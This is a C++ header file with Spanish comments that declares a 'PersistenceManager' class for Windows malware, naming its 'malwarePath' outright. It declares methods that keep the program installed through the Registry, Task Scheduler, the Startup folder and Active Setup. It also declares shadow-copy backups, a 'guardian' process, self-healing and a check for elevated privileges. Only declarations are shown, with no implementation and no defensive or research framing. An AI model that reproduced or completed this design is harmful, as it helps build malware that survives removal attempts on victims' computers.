#pragma once

#include <windows.h>
#include <string>
#include <vector>

class PersistenceManager {
private:
    std::string malwarePath;
    bool installed;

    // Métodos de instalación
    bool InstallViaRegistry();
    bool InstallViaTaskScheduler();
    bool InstallViaStartupFolder();
    bool InstallViaActiveSetup();

    // Métodos de protección
    bool CreateShadowCopies();
    bool RegisterGuardian();

public:
    PersistenceManager();
    explicit PersistenceManager(const std::string& path);

    bool Install();
    bool Uninstall();
    bool CheckInstallation() const;

    // Auto-curación
    bool SelfHeal();
    bool IsAlive() const;

    // Diagnóstico: bitmask 1=registro, 2=tarea, 4=copia, 8=inicio
    int VerifyPersistence() const;
    bool TaskExists() const;
    std::vector<std::string> BackupPaths() const;

    // Getters/Setters
    void SetMalwarePath(const std::string& path);
    std::string GetMalwarePath() const;
    bool IsInstalled() const;

    // Método estático para verificar privilegios
    static bool IsProcessElevated();

private:
    std::string GetCurrentExecutablePath() const;
};
